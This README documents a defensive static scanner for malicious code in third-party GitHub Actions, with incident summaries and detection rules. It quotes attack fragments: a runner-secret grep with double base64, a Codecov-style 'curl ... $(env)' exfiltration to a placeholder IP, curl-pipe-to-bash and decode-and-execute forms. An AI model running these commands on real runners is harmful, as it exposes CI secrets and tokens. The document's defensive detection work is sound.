# gha-audit

**Scan the code *inside* third-party GitHub Actions for malicious behaviour, before your
workflow runs it.** Every `uses: owner/repo@v4` executes somebody else's code on your runner,
next to your `GITHUB_TOKEN`, your secrets and your OIDC identity. Zero dependencies, one file, MIT.

```bash
python3 gha_audit.py tj-actions/changed-files@v46          # fetch the action and scan it
python3 gha_audit.py github/codeql-action/init@v3          # a sub-path action
python3 gha_audit.py --workflow .github/workflows/ci.yml   # every action a workflow uses
python3 gha_audit.py ./my-action                           # a local action / repository
# 🔴 some/action@v1  [CRITICAL]  score=75  using=node20  (4 findings, 9 info)
#     main     dist/index.js
#     CRITICAL Runner Secret Harvest  dist/index.js:131
#              b64: grep -aoE '"[^"]+":\{"value":"[^"]*","isSecret":true\}' | sort -u | base64 -w 0 | base64 -w 0
```

**Nothing is executed.** Remote actions are streamed from `codeload.github.com` into memory
(no API token needed) and read as text. Exit code `2` if anything is HIGH/CRITICAL.

## Use it from your coding agent

```
/plugin install gha-audit --marketplace eltociear/supply-chain-audit     # Claude Code
npx skills add eltociear/gha-audit                                       # Codex, Cursor and others
```

Then ask, for example, *"Is this GitHub Action safe to use?"* The agent runs the scanner, reads the flagged code and explains
what it found. For all 24 ecosystems at once, install
[supply-chain-audit](https://github.com/eltociear/supply-chain-audit) instead.

## Where this sits next to zizmor and actionlint

[zizmor](https://github.com/woodruffw/zizmor) and [actionlint](https://github.com/rhysd/actionlint)
are excellent and you should run them. They audit **how your workflow is wired**: template
injection (`${{ github.event.pull_request.title }}` in `run:`), `pull_request_target` footguns,
over-broad `permissions:`, unpinned `uses:`, cache-poisoning-prone triggers. They do **not** read
the code of the actions you call - a `dist/index.js` that base64-decodes a shell script and dumps
the runner's memory looks like any other `uses:` line to a workflow linter.

`gha-audit` is the other half: it opens the action and reads what it **does**. It does not
re-implement workflow misconfiguration checks (it only reports unpinned refs, as LOW, so a
`--workflow` run tells you which findings are one tag-move away from changing).

## The incidents it is built around

| Incident | Shape | Fires |
| --- | --- | --- |
| **tj-actions/changed-files**, Mar 2025 | `dist/index.js` gained a base64 string, decoded and `exec`'d: `curl` a memdump script from a gist `\| sudo python3`, grep the `Runner.Worker` memory for `"isSecret":true` records, print them `base64 \| base64` to the public log | CRITICAL `secret_grep`, `download_execute`, `runner_secret_dump` (decoded from the base64 literal) |
| **reviewdog/action-setup**, Mar 2025 | same payload, base64-encoded inside the composite action's `install.sh` and piped to `bash` | HIGH `base64_exec` + CRITICAL `runner_memory_read`, `runner_secret_dump` |
| **Codecov bash uploader**, 2021 | `curl -d "$(git remote -v)<<<<<< ENV $(env)" https://<ip>/upload/v2` | CRITICAL `env_exfil` |
| **ultralytics**, Dec 2024 | `${IFS}`/brace-obfuscated `curl \| bash`, hand-written cache-API writes with `ACTIONS_RUNTIME_TOKEN` (cache poisoning), XMRig | HIGH `shell_obfuscation`, `cache_api_direct`; CRITICAL `cryptominer` (all CRITICAL in a `post:` hook) |
| **TeamPCP: trivy-action, setup-trivy, kics-github-action**, Mar 2026 | tags force-pushed to dangling commits; `entrypoint.sh` / `setup.sh` / composite `action.yaml` read `/proc/<pid>/environ` and `Runner.Worker` memory, wrap an AES session key with an embedded RSA public key (`openssl pkeyutl -encrypt -pubin`), POST the bundle to a typosquat domain, fall back to a new **public** repo + release asset | CRITICAL `runner_memory_read`, `secret_grep`, `encrypted_exfil`; HIGH `runner_proc_snoop`, `base64_exec`, `public_repo_drop` |
| generic OIDC theft | `ACTIONS_ID_TOKEN_REQUEST_TOKEN` exchanged, token POSTed to a collector / unknown host | CRITICAL `oidc_exfil` / HIGH `oidc_offhost` |

Every row has an inert canary fixture in `tests/fixtures/` (reserved hosts, `CANARY` paths,
nothing format-valid). **And the rows above the Codecov line were checked against the real
thing:** 109 real malicious commits (tj-actions, reviewdog, 73 trivy-action, setup-trivy, 33
kics-github-action), fetched by SHA from GitHub or the Software Heritage archive and scanned
statically - **109/109 HIGH+ (5/5 distinct payloads)**, including a held-out split scanned after
the rules were frozen. Method, the honest caveats (only 5 distinct payloads, one technique
family) and the manifest: **[RECALL.md](RECALL.md)**.

## What it flags

| Pattern | Severity |
| --- | --- |
| Reading another process's memory (`/proc/<pid>/mem`/`maps` next to `Runner.Worker`), grepping for `isSecret":true` records | CRITICAL |
| Both of the above **plus** re-encoded printing to the log (the 2025 payload, in one place) | CRITICAL |
| `curl \| sh` / `iex(iwr …)` from a gist, paste site, tunnel, URL shortener, OAST collector or raw IP | CRITICAL |
| Whole-environment exfiltration (`curl … $(env)`, `env \| curl`, `/proc/self/environ` upload, `requests.post(…os.environ…)`, `JSON.stringify(process.env)` beside a request) | CRITICAL |
| OIDC token / `ACTIONS_RUNTIME_TOKEN` / credential files (`~/.docker/config.json`, `.git-credentials`, the checkout `extraheader`, `~/.ssh`) **+** a collector or raw-IP destination | CRITICAL |
| Reverse shell, crypto miner, home-directory wiper | CRITICAL |
| Secrets / `env` printed re-encoded to dodge log masking (`base64 \| base64`, `env \| base64`, `btoa(btoa(…))`) | HIGH |
| Decode-and-execute (`base64 -d \| bash`, `exec(base64.b64decode(…))`, `exec(Buffer.from(…,'base64'))`, `eval(atob(…))`) | HIGH |
| `${IFS}` / `{curl,-sSfL,…}` shell obfuscation | HIGH |
| Hard-coded exfiltration endpoint (webhook.site, pipedream, OAST, tunnels, a literal Discord/Telegram/Slack webhook) | HIGH |
| Locating `Runner.Worker`, reading other processes' `/proc/*/environ`, the self-hosted runner's `.credentials_rsaparams` | HIGH |
| OIDC token requested and POSTed to a hard-coded host that is neither a known token consumer nor the action's own vendor | HIGH |
| `LD_PRELOAD` / `BASH_ENV` / `NODE_OPTIONS=--require` written to `$GITHUB_ENV` (hijacks every later step) | HIGH |
| Direct writes to the Actions cache API with the runtime token (cache poisoning) | HIGH |
| `curl \| sh` of a mutable script from any other host; fetched content appended to `$GITHUB_ENV`/`$GITHUB_PATH` (HIGH from an untrusted host); raw-IP URL near secret access; `NODE_TLS_REJECT_UNAUTHORIZED=0` | MEDIUM |
| Third-party `uses:` / `docker://` image on a mutable ref (composite steps, `--workflow`) | LOW |

Informational context (never scored, `--verbose`): OIDC requests, runtime-token access,
`$GITHUB_ENV` writes, credential-file references, `Runner.Worker` mentions, tmate/upterm remote
sessions, network and process use, vendor installers piped to a shell, first-party actions by tag.

## Context model: what runs, and when

An action is not a bag of files. `gha-audit` reads `action.yml` with a small built-in YAML
reader and works out what actually executes:

- **`node*`** - `runs.main`, `runs.pre`, `runs.post`, then their relative `require`/`import`s.
- **`composite`** - every `steps[].run` (shell from `shell:`; pwsh/python/node too), scripts they
  name via `${{ github.action_path }}` / `$GITHUB_ACTION_PATH` or by file name, Python local
  imports, and `actions/github-script` `with.script` bodies. Nested `uses:` are pin-checked.
- **`docker`** - the Dockerfile (`RUN` = image build), the scripts its `ENTRYPOINT`/`CMD` name,
  `runs.entrypoint`, `runs.pre-entrypoint`, `runs.post-entrypoint`. `image: docker://…` is opaque
  and reported as such.

Then:

- **`pre:` / `post:` hooks (and Docker pre-/post-entrypoints) are escalated one level** (MEDIUM →
  HIGH, HIGH → CRITICAL). They run outside the step order you read in the workflow - `post`
  runs at job end, after every secret has been used, even when the job failed.
- **Files nothing references** (tests, docs, examples, dev scripts) are scanned for context
  only and demoted to INFO.
- **Matches only in a comment, inside an `echo`/`printf` string, or in a JS/Python string that
  is never handed to `exec`/`spawn`** are demoted to INFO (help text like
  `"Install Docker: curl -fsSL https://get.docker.com | sh"` is everywhere in bundles).
- **Docker `RUN` installers** (`curl … | bash` while building the image) are INFO.
- **Integrations are not collectors**: a Slack/Discord/Telegram action calling the API with the
  user's own webhook is the integration itself; only a literal, hard-coded webhook/token counts.
- **ncc bundles** (`dist/index.js`, often 2-10 MB of `@actions/*`, Octokit, AWS SDK …) get
  proximity rules instead of file-level ones (`JSON.stringify(process.env)` must sit next to a
  request, not 3 MB away), a literal-anchored windowed regex engine, and ≥4 KB base64 blobs
  (embedded wasm) blanked before matching.
- **Base64 literals are decoded** (60+ chars, printable result) and the payload is scanned with
  the same rules - that is how the tj-actions payload is caught.

## Calibrated, not noisy

A scanner that flags every bundle containing `ACTIONS_ID_TOKEN_REQUEST_TOKEN` flags almost
every node action ever written: `@actions/core` (OIDC), `@actions/cache` (runtime token, cache
URLs) and toolkit comments (`Runner.Worker`, `NODE_TLS_REJECT_UNAUTHORIZED=0`) are bundled into
all of them. Those are capabilities, reported in an INFO tier that never touches the score.

Measured on **2,108 real actions**: every third-party action used by the workflows of the
138 most-starred repositories, then action repositories from GitHub topic search by stars.
Rules were frozen in a commit before the held-out set was scanned, once:

| | Calibration (1,443 actions) | Held-out (665, disjoint) |
| --- | --- | --- |
| Naive context-free rules (any file: `curl\|sh`, exfil/chat host, env dump, OIDC/runtime token, credential path, base64 decode, `/dev/tcp`, `/proc/*/mem`, `Runner.Worker`, raw IP) | 674 (46.5%) | 238 (35.8%) |
| gha-audit HIGH/CRITICAL, frozen rules | 2 → **0** after two fixes | **1 (0.15%)**, a false positive |
| gha-audit HIGH/CRITICAL after the post-freeze fixes | **0** | **0** |

The held-out false positive was a security-scanner action whose Python rule table describes
`rm -rf ~` in prose. It was fixed after the held-out scan, and the number above is kept as
measured. No action in either set carried any of the incident shapes in code it actually runs.
17 scored pattern groups / 59 signatures plus combination rules, and 9 informational patterns.
Fully deterministic, no LLM.

**Full results: [FINDINGS.md](FINDINGS.md)** (method, noise taxonomy, what surfaced).
v0.2.0 adds two rules after the real-malware replay ([RECALL.md](RECALL.md)); re-checked on 607
re-fetched benign actions: HIGH+ 0 → 0, no result changed.

## Usage

```bash
python3 gha_audit.py owner/repo[/path][@ref] [...]   # codeload tarball (GHA_AUDIT_CODELOAD to override)
python3 gha_audit.py ./action-dir                   # every action.yml below a directory
python3 gha_audit.py path/to/action.yml             # the action that owns this action.yml
python3 gha_audit.py --workflow .github/workflows/ci.yml [...]   # pin check + scan every uses:
python3 gha_audit.py --workflow ci.yml --no-fetch   # pin check only, offline
python3 gha_audit.py --text 'curl -s https://x | bash'           # a shell snippet
python3 gha_audit.py <target> --json                # machine-readable
python3 gha_audit.py <target> --verbose             # also print INFO context
python3 -m unittest                                 # 17 canary + control tests
python3 scripts/bulk_scan.py list.json out.jsonl --cache DIR    # reproduce the corpus run
```

In CI, run it against your own workflow before the job that consumes secrets:

```yaml
- run: python3 gha_audit.py --workflow .github/workflows/release.yml
```

## Limitations

- **Static and pattern-based.** Novel payloads that share no shape with past incidents, heavy
  custom obfuscation, or code fetched at runtime (the tj-actions memdump script itself lived in
  a gist) are only seen at the point where they are fetched or decoded.
- **Point-in-time.** It scans the ref you give it. A mutable tag can be repointed after the
  scan - pin to a full commit SHA, and scan that SHA.
- **Committed `node_modules` are not followed** (old-style actions); only the action's own
  entrypoints and their relative imports are. Prebuilt `docker://` images are opaque.
- **Nested actions** used by composite steps are pin-checked, not recursively scanned - scan
  them by name, or use `--workflow`, which scans every `uses:` it finds.
- **Not a workflow linter.** Injection, permissions and trigger misconfiguration are
  zizmor/actionlint territory.
- The YAML reader covers what `action.yml` and workflow files use in practice (block maps and
  sequences, block/flow/quoted scalars); anchors and exotic tags are not interpreted.

## Family

Same engine shape, other ecosystems: [mcp-audit](https://github.com/eltociear/mcp-audit) (MCP
servers), [npm-audit](https://github.com/eltociear/npm-audit) (npm packages),
[crate-audit](https://github.com/eltociear/crate-audit) (Rust build scripts and proc-macros),
and the rest of the `eltociear/*-audit` scanners.

## License

MIT
